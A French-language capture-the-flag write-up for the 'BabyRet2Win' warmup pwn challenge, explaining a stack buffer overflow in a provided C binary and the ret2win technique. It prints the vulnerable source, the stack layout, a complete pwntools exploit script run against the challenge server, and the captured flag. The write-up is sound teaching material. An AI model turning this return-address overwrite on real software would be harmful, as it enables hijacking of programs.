# BabyRet2Win — Warmup (pwn)

- **ID :** 80
- **Catégorie :** warmup
- **Type :** dynamic
- **Service :** `nc warmup-baby-ret2win.challenges.bsides.shellmates.club 12004`
- **Fichiers fournis :** `dist.zip` (`main.c`, `Dockerfile`, binaire `chall`)
- **Flag :** `shellmates{r3turn_t0_s3nd3r_r3turn_t0_w1n}`

## 1. Contexte et énoncé

> There is a function that gives you the flag. Nobody calls it.

C'est le grand classique du **ret2win** : une fonction `win()` existe dans le
binaire et affiche le flag, mais aucun chemin normal ne l'appelle. Il va
falloir détourner l'adresse de retour d'une fonction vulnérable.

## 2. Analyse du code et du binaire

```c
static void win(void) {
    char buf[128];
    int fd = open("flag.txt", O_RDONLY);
    ssize_t n = read(fd, buf, sizeof(buf));
    if (n > 0) write(1, buf, n);
    _exit(0);
}

static void vuln(void) {
    char name[32];
    printf("Name: ");
    read(0, name, 0x100);
    puts("Bye.");
}
```

`name` fait 32 octets et `read` en lit jusqu'à `0x100` : débordement de pile
direct.

Avec `checksec` :

```text
RELRO: Partial RELRO
Stack: No canary found
NX: Enabled
PIE: No PIE (0x400000)
```

Le binaire n'est **pas PIE** : les adresses sont fixes. On récupère facilement
celles de `win` et d'un gadget `ret` :

```text
$ nm -n chall | grep -E ' win| vuln| main'
00000000004011f6 t win
0000000000401267 t vuln
00000000004012af T main

$ objdump -d -M intel chall | sed -n '/<vuln>:/,/<main>:/p'
```

La fonction `vuln` réserve `0x20` octets pour `name` (`sub rsp,0x20`), puis
`read` lit dans `[rbp-0x20]`. Le layout de la pile est donc :

```text
rbp-0x20  [ name (32 octets)           ]
rbp       [ saved rbp (8 octets)       ]
rbp+0x8   [ adresse de retour (8 octets) ]
```

Il faut donc **40 octets** pour atteindre l'adresse de retour : 32 pour `name`
+ 8 pour le `saved rbp`.

![Ghidra — décompilation de la fonction win()](img/bsides/ghidra-babyret2win.png)

*Capture Ghidra : la fonction `win()` ouvre `flag.txt` et l'envoie sur stdout — il faut donc y sauter.*

## 3. Exploitation

On écrase l'adresse de retour par celle de `win` (`0x4011f6`). On ajoute
souvent un gadget `ret` (`0x40101a`) avant `win` pour respecter l'alignement
de la pile sur 16 octets ; ici, le test local montre que les deux fonctionnent,
mais le gadget `ret` est une bonne habitude car certaines fonctions libc
utilisent des instructions `movaps` qui plantent si `rsp` n'est pas aligné.

Payload :

```python
b"A" * 32            # remplit name
+ p64(0)             # saved rbp (valeur arbitraire)
+ p64(ret_gadget)    # alignement optionnel
+ p64(win)           # adresse de retour -> win()
```

Script complet (`challenges/warmup/babyret2win/solve.py`) :

```python
from pwn import *

elf = ELF("./chall", checksec=False)
win = elf.symbols["win"]          # 0x4011f6
ret = next(elf.search(asm("ret"))) # 0x40101a

p = remote("warmup-baby-ret2win.challenges.bsides.shellmates.club", 12004)
p.recvuntil(b"Name: ")
p.send(b"A" * 40 + p64(ret) + p64(win))
print(p.recvall(timeout=5).decode(errors="replace"))
```

Sortie contre le service distant :

```text
Bye.
shellmates{r3turn_t0_s3nd3r_r3turn_t0_w1n}
```

## 4. Pourquoi ça marche

Quand `vuln` arrive à sa fin, elle exécute `leave` (qui restaure `rbp` et
remet `rsp` au bon endroit) puis `ret`. Le `ret` dépile l'adresse de retour
située à `rbp+8` et saute dessus. Comme on a remplacé cette adresse par
`win`, le flot d'exécution part dans `win`, qui ouvre `flag.txt` et l'écrit
sur la sortie standard. Le `ret` supplémentaire ne fait que dépiler un mot
de plus avant d'entrer dans `win`, ce qui ajuste l'alignement.

## 5. Pièges de débutant

- **Se tromper d'offset.** Le `saved rbp` fait 8 octets : l'offset jusqu'à
  l'adresse de retour est 32 + 8 = 40, pas 32.
- **Oublier que le binaire pourrait être PIE.** Ici, heureusement, `No PIE`
  est explicitement compilé (`gcc -no-pie`) ; sinon il aurait fallu un leak.
- **Négliger l'alignement de la pile.** Un exploit qui marche avec `win` peut
  planter dès qu'on ajoute un `ret` de trop ou pas assez ; tester en local
  avec le même binaire que le service permet de vérifier.
- **Chercher un `system("/bin/sh")`.** Ce n'est pas nécessaire : `win` fait
  déjà tout le travail.

## 6. Fichiers produits

- `challenges/warmup/babyret2win/solve.py` — exploit testé contre le service distant
- `challenges/warmup/babyret2win/chall` — binaire extrait de `dist.zip`
